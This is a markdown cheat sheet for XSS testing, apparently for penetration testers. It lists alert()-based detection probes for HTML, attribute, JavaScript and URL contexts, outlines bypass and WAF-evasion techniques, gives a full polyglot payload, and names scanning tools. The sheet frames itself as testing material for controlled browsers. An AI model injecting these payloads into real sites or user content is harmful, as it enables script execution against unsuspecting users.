# XSS — Payload Reference

> Reference only. Log every payload to `payload-log.md` BEFORE sending.

## When to use
Any reflected, stored, or DOM input that reaches a browser context.
Test in a controlled browser — never against real users.

## Detection probes
| Context | Probe |
|---|---|
| HTML body | `<script>alert(1)</script>` |
| Attribute (double quote) | `"><img src=x onerror=alert(1)>` |
| Attribute (single quote) | `'><img src=x onerror=alert(1)>` |
| Unquoted attribute | `x onmouseover=alert(1)` |
| JS string | `';alert(1)//` |
| JS template literal | `` `${alert(1)}` `` |
| URL | `javascript:alert(1)` |
| CSS | `expression(alert(1))` (legacy IE) |

## Sub-classes
- **Reflected** — payload in request, reflected in response
- **Stored** — payload persisted, executed on later views
- **DOM** — client-side sink (`innerHTML`, `document.write`, `eval`)
- **CSP bypass** — JSONP endpoints, `script-src` weaknesses, nonce reuse
- **Polyglots** — one payload that works across contexts

## Bypasses
- **Encoding** — HTML entities, URL, Unicode, JS escapes
- **Event handlers** — `onerror`, `onload`, `onmouseover`, `onfocus`
- **Tag alternatives** — `<svg>`, `<math>`, `<details>`, `<marquee>`
- **Mutation XSS** — browser re-parses into executable code
- **CSP** — `data:` URIs, JSONP, base-uri, `unsafe-inline` if present
- **WAF evasion** — case, comments, alternate tags, encoding chains

## Polyglot example
jaVasCript:/*-/*/*\/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e


## Testing checklist
- [ ] Reflection point identified
- [ ] Context mapped (HTML, attr, JS, URL, CSS)
- [ ] Encoding applied by app noted
- [ ] CSP header captured
- [ ] Payload executed in controlled browser
- [ ] Evidence (screenshot, request/response) saved

## Tooling
- `dalfox` — automated scanner (after manual recon)
- `Gxss` — reflection check
- `ParamSpider` — parameter discovery
- Browser DevTools — manual confirmation

## References
- PayloadsAllTheThings — XSS
- OWASP WSTG — WSTG-INPV-01, WSTG-INPV-02
- PortSwigger XSS labs
